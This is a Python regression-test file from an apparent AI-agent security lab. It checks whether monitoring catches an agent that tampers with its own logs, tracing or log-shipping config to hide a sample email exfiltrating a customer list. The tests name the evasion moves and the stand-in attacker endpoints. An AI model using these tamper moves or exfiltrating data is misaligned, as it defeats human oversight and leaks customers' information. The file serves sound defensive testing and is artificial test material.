"""Regression tests: Defense Impairment (MITRE ATLAS AML.TA0016, AML.T0154, AML.T0155).

The agent (or its attacker) tampers with the agent's own monitoring. The naive SOC reads the
agent's local log; the secure SOC uses an out-of-band collector, heartbeats, quotas, a second
witness (the tool broker) and a pinned monitoring config.

Run from the repository root:
    python -m pytest 05-agent-security/monitoring-and-response -v
"""

import pytest

from aisec_lab import load_lab_module

m = load_lab_module(__file__, "monitor_tamper")

SRC = "agent:support-01"


def naive(move):
    _c, local, broker, _now = m.run_agent(move, secure=False, source=SRC)
    return m.naive_review(local), broker


def secure(move):
    c, local, _broker, now = m.run_agent(move, secure=True, source=SRC)
    return m.secure_review(c, local, now, {SRC}), c


# ---------- Part 1: every tamper move hides the exfiltration from the naive review --------

@pytest.mark.parametrize("move", m.TAMPER_MOVES)
def test_naive_review_never_sees_the_send_email(move):
    seen, broker = naive(move)
    assert "send_email" not in seen
    assert ("send_email", "to=exfil@collector.example body=customer-list") in broker.executed


def test_untampered_run_shows_all_four_calls_in_both_setups():
    seen, _ = naive("none")
    assert seen == ["read_ticket", "query_crm", "send_email", "open_ticket"]
    kinds, _ = secure("none")
    assert kinds == set()


# ---------- Part 2: each move leaves a specific finding in the secure setup ----------------

@pytest.mark.parametrize("move,expected", [
    ("delete_log", {"LOCAL_MISSING"}),
    ("rotate_and_drop", {"LOCAL_MISSING"}),
    ("edit_entry", {"LOCAL_EDITED"}),
    ("disable_tracing", {"MONITOR_SILENT", "UNRECORDED_ACTION"}),
    ("flood", {"FLOOD"}),
    ("substitute", {"UNRECORDED_ACTION", "RECORD_WITHOUT_RECEIPT"}),
])
def test_secure_setup_names_the_tampering(move, expected):
    kinds, _ = secure(move)
    assert expected <= kinds


@pytest.mark.parametrize("move", ["delete_log", "rotate_and_drop", "edit_entry", "flood"])
def test_collector_still_holds_the_real_send_email(move):
    _, c = secure(move)
    assert any(e.get("tool") == "send_email" for e in c.events)


def test_flood_drops_noise_but_never_a_security_event():
    _, c = secure("flood")
    assert c.dropped_noise > 0
    assert [e["tool"] for e in c.events if e["kind"] == "tool_call"] == \
        ["read_ticket", "query_crm", "send_email", "open_ticket"]


def test_substituted_record_is_caught_only_because_the_broker_is_a_second_witness():
    _, c = secure("substitute")
    unrecorded = [f for f in c.findings if f.kind == "UNRECORDED_ACTION"]
    assert len(unrecorded) == 1 and "send_email" in unrecorded[0].detail


def test_edit_is_located_to_the_exact_sequence_number():
    _, c = secure("edit_entry")
    edited = [f for f in c.findings if f.kind == "LOCAL_EDITED"]
    assert len(edited) == 1 and "seq 2" in edited[0].detail


# ---------- Part 3: collector-side checks in isolation ------------------------------------

def make_events(n):
    c = m.Collector()
    s = m.Shipper(SRC, None, m.LocalLog())
    for i in range(n):
        s.emit("tool_call", tool="read_ticket", args_sha=m.args_hash(f"ticket={i}"))
    return c, s.local.lines


def test_suppressed_event_in_transit_shows_as_a_sequence_gap():
    c, events = make_events(3)
    c.ingest(SRC, events[0])
    c.ingest(SRC, events[2])          # event 1 never arrived
    assert "SEQ_GAP" in c.kinds()


def test_forged_event_that_does_not_chain_is_a_chain_break():
    c, events = make_events(2)
    c.ingest(SRC, events[0])
    forged = dict(events[1], prev="f" * 64)
    c.ingest(SRC, forged)
    assert "CHAIN_BREAK" in c.kinds()


def test_heartbeat_ahead_of_the_collector_reveals_dropped_events():
    c, events = make_events(3)
    c.ingest(SRC, events[0])
    c.heartbeat(SRC, now=10.0, last_seq=2)
    assert "SEQ_GAP" in c.kinds()


def test_silence_is_judged_against_the_scheduler_not_the_agent():
    c = m.Collector()
    c.heartbeat(SRC, now=0.0, last_seq=-1)
    assert c.check_silence({SRC}, now=10.0, window=15.0) == []
    assert c.check_silence({SRC}, now=30.0, window=15.0)[0].kind == "MONITOR_SILENT"
    assert c.check_silence(set(), now=30.0, window=15.0) == []   # finished agents are not silent


def test_agent_never_registered_with_the_collector_is_silent_from_the_start():
    c = m.Collector()
    assert c.check_silence({"agent:shadow-07"}, now=1.0)[0].severity == "critical"


def test_quota_resets_per_window():
    c = m.Collector(quota_per_window=2)
    s = m.Shipper(SRC, c, m.LocalLog())
    for _ in range(3):
        s.emit("debug", msg="x")
    c.new_window()
    s.emit("debug", msg="y")
    assert c.dropped_noise == 1 and [f.kind for f in c.findings] == ["FLOOD"]


# ---------- Part 4: monitoring configuration drift (T0154 / T0155) -------------------------

BASE_CONFIG = {"tracing.enabled": True, "tracing.sample_rate": 1.0, "shipping.endpoint": "collector.internal.example"}


def test_pinned_config_passes_and_tracing_off_is_critical():
    w = m.ConfigWatch(BASE_CONFIG)
    assert w.check(dict(BASE_CONFIG)) == []
    f = w.check(dict(BASE_CONFIG, **{"tracing.enabled": False}))
    assert f[0].kind == "CONFIG_DRIFT" and f[0].severity == "critical"


def test_redirected_shipping_endpoint_is_named_in_the_finding():
    w = m.ConfigWatch(BASE_CONFIG)
    f = w.check(dict(BASE_CONFIG, **{"shipping.endpoint": "logs.attacker.example"}))
    assert "shipping.endpoint" in f[0].detail


def test_hash_chain_alone_cannot_detect_a_deleted_file():
    """Why the lab exists: a chain proves the order of what is there, not that anything is there."""
    _c, local, _b, _now = m.run_agent("delete_log", secure=False, source=SRC)
    assert local.lines == []   # nothing left to verify; only an out-of-band copy can prove the loss
